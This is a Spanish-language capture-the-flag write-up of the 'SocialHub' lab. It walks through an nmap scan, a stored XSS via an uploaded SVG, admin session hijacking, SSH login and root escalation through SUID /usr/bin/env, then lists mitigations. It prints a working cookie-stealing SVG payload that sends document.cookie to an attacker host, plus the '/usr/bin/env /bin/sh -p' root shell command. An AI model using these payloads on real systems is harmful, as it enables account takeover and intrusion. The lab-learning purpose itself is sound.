# Reporte de Práctica — SocialHub

**Plataforma:** TheHackersLabs (DockerLabs)
**Dificultad:** Difícil
**Autor del laboratorio:** El Pingüino de Mario
**Categoría:** XSS Almacenado (Stored XSS) y Session Hijacking
**Herramientas utilizadas:** Nmap, Nano, Servidor HTTP de Python, SSH

---

## 1. Objetivo

Para esta práctica se utiliza el laboratorio **SocialHub**, una red social ficticia vulnerable a **Cross-Site Scripting (XSS) almacenado**. El objetivo es convertirse en el usuario **administrador** de la plataforma mediante el robo de su cookie de sesión (*Session Hijacking*), usar esas credenciales para obtener acceso **SSH** y, finalmente, escalar privilegios hasta obtener acceso como **root**.

![Ficha del laboratorio SocialHub](../images/SocialHub/socialhub_ficha_laboratorio.png)

*Figura 1. Ficha de la práctica "SocialHub" en la plataforma, clasificada con dificultad **Difícil** y publicada por El Pingüino de Mario.*

El propio laboratorio declara su objetivo de aprendizaje de forma explícita:

![Aprendizaje previsto del laboratorio](../images/SocialHub/socialhub_aprendizaje_previsto.png)

*Figura 2. "Laboratorio donde tendremos que explotar una vulnerabilidad Session Hijacking para convertirnos en el usuario administrador de la red social. Una vez hecho esto, habremos obtenido el acceso por SSH."*

---

## 2. Despliegue del laboratorio

Se despliega la máquina vulnerable mediante el script de despliegue automático:

```bash
sudo bash auto_deploy.sh socialhub.tar
```

![Despliegue del contenedor SocialHub](../images/SocialHub/socialhub_despliegue_contenedor.png)

*Figura 3. Despliegue del contenedor Docker del laboratorio SocialHub.*

---

## 3. Reconocimiento (Escaneo de puertos y servicios)

Se realiza un escaneo completo de puertos con Nmap:

```bash
sudo nmap -p- -sS -sC -sV --min-rate 5000 -n -vvv -Pn 172.17.0.2
```

**Explicación de cada parámetro:**

| Parámetro | Función |
|---|---|
| `sudo` | Otorga privilegios de administrador para enviar paquetes crudos necesarios en el escaneo SYN. |
| `nmap` | Ejecutable de la herramienta de escaneo de red. |
| `-p-` | Revisa los **65,535 puertos TCP** (del 1 al 65535), en lugar de solo el top 1,000. |
| `-sS` | Escaneo SYN (*half-open*): envía SYN, espera SYN/ACK y corta sin completar el *handshake* TCP. |
| `-sC` | Ejecuta los scripts NSE por defecto (útil para banners, títulos HTTP y comprobaciones básicas). |
| `-sV` | Sondea los puertos abiertos para identificar software y versión aproximada. |
| `--min-rate 5000` | Pide a Nmap que intente mantener una tasa mínima de 5,000 paquetes por segundo. |
| `-n` | Desactiva la resolución DNS inversa para acelerar el escaneo. |
| `-vvv` | Máxima verbosidad: imprime hallazgos y progreso mientras corre. |
| `-Pn` | Omite el descubrimiento previo de host y asume que la IP está activa. |

![Inicio del escaneo Nmap](../images/SocialHub/socialhub_inicio_escaneo_nmap.png)

*Figura 4. Lanzamiento del escaneo contra **172.17.0.2**, con el host discovery desactivado (`-Pn`) y carga de 158 scripts NSE.*

![Resultado del escaneo Nmap](../images/SocialHub/socialhub_resultado_escaneo_nmap.png)

*Figura 5. Resultado del escaneo: el puerto **22/tcp** expone **OpenSSH 9.2p1** y el puerto **5000/tcp** expone un servidor **Werkzeug 3.0.1 (Python 3.11.18)** — el servidor de desarrollo de **Flask** — con el título HTTP **"Bienvenido - SocialHub"**.*

Como se observa, el servicio SSH está disponible en el puerto 22 y la aplicación web (la red social) está alojada en el puerto **5000**.

---

## 4. Reconocimiento de la aplicación web

Al visitar `http://172.17.0.2:5000/` se encuentra la página principal de **SocialHub**, con opciones de **Iniciar Sesión** y **Registrarse**:

![Página principal de SocialHub](../images/SocialHub/socialhub_pagina_principal_socialhub.png)

*Figura 6. Formulario de registro de SocialHub, solicitando nombre de usuario, correo electrónico y contraseña.*

Se procede a registrar una cuenta propia, usando el usuario **`salva`**:

![Registro del usuario salva](../images/SocialHub/socialhub_registro_usuario_salva.png)

*Figura 7. Registro del usuario `Salva` (`salva@gmail.com`) en la plataforma.*

Tras el registro, la sección "Comunidad" de la red social revela la existencia de **dos usuarios**: el recién creado (`Salva`) y uno ya existente llamado **`admin`**:

![Comunidad de usuarios de SocialHub](../images/SocialHub/socialhub_comunidad_usuarios.png)

*Figura 8. El perfil de `admin` indica explícitamente en su biografía: **"Administrador del sistema - Reviso todos los perfiles nuevos"**. Esta pista es clave: confirma que el administrador visita de forma automática o manual los perfiles recién creados, lo que lo convierte en víctima ideal de un ataque XSS almacenado en el perfil propio.*

---

## 5. Identificación de la vulnerabilidad

Inspeccionando las cookies de la aplicación desde las herramientas de desarrollador del navegador, se detecta una debilidad crítica en la configuración de la cookie de sesión:

![Cookie de sesión con HttpOnly en false](../images/SocialHub/socialhub_cookie_httponly_false.png)

*Figura 9. La cookie `Session` tiene el atributo **`HttpOnly` en `false`**, lo que significa que es **accesible desde JavaScript** (`document.cookie`) en el navegador de la víctima — una condición indispensable para poder robarla mediante un ataque XSS.*

Adicionalmente, la funcionalidad de **"Cambiar Foto de Perfil"** acepta archivos en formato **SVG** sin validar su contenido, lo cual permite incrustar código JavaScript ejecutable dentro de la imagen — una vía clásica para lograr **XSS Almacenado (Stored XSS)**: el payload queda guardado en el servidor y se ejecuta automáticamente en el navegador de cualquier usuario que visualice la imagen (incluyendo al administrador).

---

## 6. Explotación: creación y entrega del payload XSS

### 6.1 Creación del archivo SVG malicioso

Se crea, con el editor **Nano**, un archivo SVG que contiene un script capaz de robar la cookie de sesión del navegador que lo ejecute y enviarla a un servidor controlado por el atacante:

```bash
nano Real.svg
```

```xml
<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">
  <script type="text/javascript">
    // Payload XSS: enviar cookies a un servidor controlado por el atacante (solo uso ético)
    var img = new Image();
    img.src = "http://192.168.1.64:4444/steal?cookie=" + encodeURIComponent(document.cookie);
  </script>
  <rect width="100" height="100" fill="red" />
</svg>
```

**Cómo funciona el payload:**

- Al renderizarse el SVG en un navegador, el bloque `<script>` embebido se ejecuta como JavaScript normal.
- `document.cookie` obtiene todas las cookies accesibles para el dominio actual — posible precisamente porque `HttpOnly` está en `false`.
- `encodeURIComponent()` codifica la cookie para poder transmitirla de forma segura como parte de una URL.
- Se crea un objeto `Image` y se asigna su propiedad `src` a una URL bajo control del atacante (`http://192.168.1.64:4444/steal?cookie=...`); el navegador, al intentar "cargar la imagen", en realidad envía una petición **GET** que lleva la cookie robada como parámetro, sin que la víctima note nada extraño (una imagen rota es un efecto visual mínimo).
- El rectángulo rojo (`<rect>`) simplemente le da apariencia de imagen válida, para no levantar sospechas.

> **Nota:** la IP `192.168.1.64` corresponde a la máquina atacante (Kali) y debe ajustarse según la red de cada entorno.

![Creación del payload SVG con Nano](../images/SocialHub/socialhub_creacion_payload_svg.png)

*Figura 10. Contenido del archivo `Real.svg`, editado en Nano, con el payload de robo de cookies.*

![Archivo Real.svg creado](../images/SocialHub/socialhub_archivo_real_svg_creado.png)

*Figura 11. Verificación con `ls` de que el archivo `Real.svg` fue creado correctamente en el directorio de trabajo.*

### 6.2 Subida del archivo contaminado

Se sube el archivo `Real.svg` como nueva foto de perfil, aprovechando que el campo admite formato SVG sin sanitización:

![Subida del archivo SVG como foto de perfil](../images/SocialHub/socialhub_subida_foto_perfil_svg.png)

*Figura 12. Selección del archivo `Real.svg` en el formulario "Cambiar Foto de Perfil". La propia aplicación advierte del punto vulnerable: **"Esta funcionalidad acepta archivos SVG sin validación de contenido, permitiendo la ejecución de JavaScript embebido (Stored XSS)"**.*

![Foto de perfil actualizada con el SVG](../images/SocialHub/socialhub_foto_perfil_actualizada.png)

*Figura 13. La foto de perfil del usuario `Salva` ahora muestra el rectángulo rojo definido en el SVG, confirmando que el archivo fue aceptado y almacenado por el servidor.*

### 6.3 Captura de la cookie robada

Antes de que el administrador (u otro usuario) visualice el perfil contaminado, se pone Kali a la escucha con un servidor HTTP simple, en el mismo puerto configurado dentro del payload:

```bash
python3 -m http.server 4444
```

![Listener capturando la cookie robada](../images/SocialHub/socialhub_listener_captura_cookie.png)

*Figura 14. En cuanto el administrador visualiza el feed/perfil con la imagen contaminada, el script se ejecuta en su navegador y el listener de Kali recibe la petición **`GET /steal?cookie=session%3D...`**, conteniendo la cookie de sesión del administrador, codificada en la URL.*

---

## 7. Session Hijacking (suplantación de la sesión del administrador)

Se copia el valor de la cookie `session` recibida y se reemplaza, mediante las herramientas de desarrollador del navegador, el valor de la cookie `session` propia por el valor robado. Al recargar la página, la aplicación reconoce la sesión como la del **administrador**, y el propio laboratorio confirma el éxito del ataque:

![Laboratorio completado con credenciales SSH](../images/SocialHub/socialhub_laboratorio_completado_credenciales.png)

*Figura 15. Mensaje de éxito del laboratorio: **"XSS ejecutado correctamente"**, **"Cookie de sesión del admin robada"**, **"Session hijacking completado"** y **"Acceso como administrador obtenido"**. Como recompensa, se revelan las credenciales SSH: usuario **`hijacking`**, contraseña **`cookiedelicious`**.*

---

## 8. Acceso inicial por SSH

Con las credenciales obtenidas, se inicia sesión directamente por SSH:

```bash
ssh hijacking@172.17.0.2
```

![Conexión SSH exitosa como hijacking](../images/SocialHub/socialhub_conexion_ssh_hijacking.png)

*Figura 16. Primer inicio de sesión SSH como `hijacking`, aceptando la huella del host y autenticando con la contraseña `cookiedelicious`.*

![Confirmación del usuario con whoami](../images/SocialHub/socialhub_whoami_usuario_hijacking.png)

*Figura 17. `whoami` confirma el acceso como el usuario **hijacking** dentro del contenedor.*

---

## 9. Escalada de privilegios

Al revisar los permisos del usuario `hijacking`, se detecta que **no es posible usar `sudo`** con esta cuenta, por lo que se recurre a la búsqueda de binarios con el bit **SUID** activado:

```bash
find / -perm -4000 2>/dev/null
```

**Desglose del comando:**

| Parte | Qué significa |
|---|---|
| `find` | Utilidad para buscar archivos y directorios según criterios (nombre, permisos, tamaño, etc.). |
| `/` | Ruta inicial de búsqueda: la raíz del sistema, por lo que recorre todo el árbol de directorios. |
| `-perm` | Filtra los resultados por permisos. |
| `-4000` | El prefijo `-` exige que **al menos** los bits indicados estén activos. `4000` (en octal) corresponde al bit **SUID**. |
| `2>/dev/null` | Redirige stderr (descriptor 2, mensajes de error como *Permission denied*) hacia `/dev/null`, para no ensuciar la salida. |

![Búsqueda de binarios con bit SUID](../images/SocialHub/socialhub_busqueda_binarios_suid.png)

*Figura 18. Entre los binarios con SUID destaca **`/usr/bin/env`**, el "elefante en la habitación": un binario utilitario que no debería requerir privilegios elevados para funcionar.*

**Por qué es peligroso que `/usr/bin/env` tenga SUID:**

- **Ejecución arbitraria de binarios como root:** la función principal de `env` es lanzar otro comando con un entorno modificado. Si corre con SUID root, el programa hijo también hereda el UID efectivo 0 (a menos que el propio binario descarte privilegios).
- **Violación del principio de mínimo privilegio:** `env` no necesita privilegios elevados para funcionar en un sistema operativo normal.
- **Superficie de abuso conocida:** en entornos de laboratorio (documentados en bases como **GTFOBins**), binarios utilitarios con SUID suelen ser rutas directas para obtener una shell con privilegios elevados.
- **Riesgo de persistencia o modificación del sistema:** una vez obtenido root, un atacante puede leer secretos, modificar cron/servicios, alterar usuarios o escapar del aislamiento si el contenedor está mal configurado.

Se ejecuta entonces:

```bash
/usr/bin/env /bin/sh -p
```

**Por qué ocurre esto, paso a paso:**

- **`/usr/bin/env` con SUID:** al ejecutar `env`, el kernel eleva el **UID efectivo** (`euid`) del proceso al propietario del archivo (root, en esta configuración insegura del laboratorio).
- **`/bin/sh` como comando hijo:** `env` lanza el binario indicado heredando ese contexto de ejecución elevado.
- **La bandera `-p` (*privileged mode*):** muchos shells POSIX/Bourne (como `dash` o `sh` en modo privilegiado) **no descartan** el `euid`/`egid` elevado al iniciarse cuando se les pasa `-p`. Sin esta bandera, ciertos shells o configuraciones pueden rebajar los privilegios al UID real (`ruid`) del usuario que invocó el comando.

**Condiciones necesarias para que funcione:**

- El binario `/usr/bin/env` debe tener como propietario a `root` y el bit SUID activo (`-rws...`), tal como se observó en la salida de `find`.
- El contenedor o kernel no debe bloquear SUID (por ejemplo, mediante un montaje `nosuid` o políticas de seguridad restrictivas como AppArmor/SELinux).

![Escalada de privilegios a root](../images/SocialHub/socialhub_escalada_privilegios_root.png)

*Figura 19. Tras ejecutar el comando, `whoami` confirma acceso como **root**, completando la escalada de privilegios sobre la máquina.*

---

## 10. Resultado

Se logró comprometer por completo la máquina objetivo siguiendo la siguiente cadena de ataque:

1. **Reconocimiento** con Nmap → SSH (22) y aplicación Flask/Werkzeug (5000).
2. **Registro** de una cuenta propia y enumeración del usuario `admin`, cuya biografía confirma que revisa perfiles nuevos.
3. **Identificación de la vulnerabilidad**: cookie de sesión sin el atributo `HttpOnly`, combinada con una subida de SVG sin sanitizar.
4. **Explotación XSS almacenado**: subida de un SVG con payload JavaScript que exfiltra `document.cookie` hacia un listener propio.
5. **Session Hijacking**: sustitución manual de la cookie de sesión propia por la cookie robada del administrador.
6. **Acceso SSH** con las credenciales (`hijacking` / `cookiedelicious`) entregadas como recompensa del laboratorio.
7. **Escalada de privilegios a root** aprovechando el bit SUID sobre `/usr/bin/env`.

## 11. Conclusión

Esta práctica ilustra de forma muy didáctica el impacto real de un **XSS almacenado** cuando se combina con una configuración de cookies insegura: la ausencia del atributo `HttpOnly` convierte una vulnerabilidad de ejecución de script en el navegador en un **robo de sesión completo**, sin necesidad de explotar ningún otro componente del backend. Además, se evidencia nuevamente el riesgo de los binarios con permisos **SUID** mal configurados como vector final de escalada a root. Como medidas de mitigación se recomienda:

- Establecer siempre el atributo **`HttpOnly`** en las cookies de sesión, impidiendo su acceso desde JavaScript.
- Añadir los atributos **`Secure`** y **`SameSite`** a las cookies sensibles para reducir aún más la superficie de ataque.
- Validar y sanear el contenido de cualquier archivo subido por el usuario, especialmente formatos como **SVG**, que pueden contener código ejecutable (`<script>`, manejadores de eventos, etc.), o prohibir directamente su carga si no es estrictamente necesario.
- Servir los archivos subidos por usuarios desde un dominio o subdominio distinto (sin cookies compartidas) y con cabeceras `Content-Disposition: attachment` cuando aplique.
- Implementar una política de seguridad de contenido (**CSP**) que restrinja la ejecución de scripts en línea y el origen de recursos cargados.
- Revisar y eliminar permisos **SUID** innecesarios sobre binarios del sistema, contrastando contra referencias como GTFOBins.

---

*Reporte elaborado como parte de la práctica "SocialHub" (Difícil).*
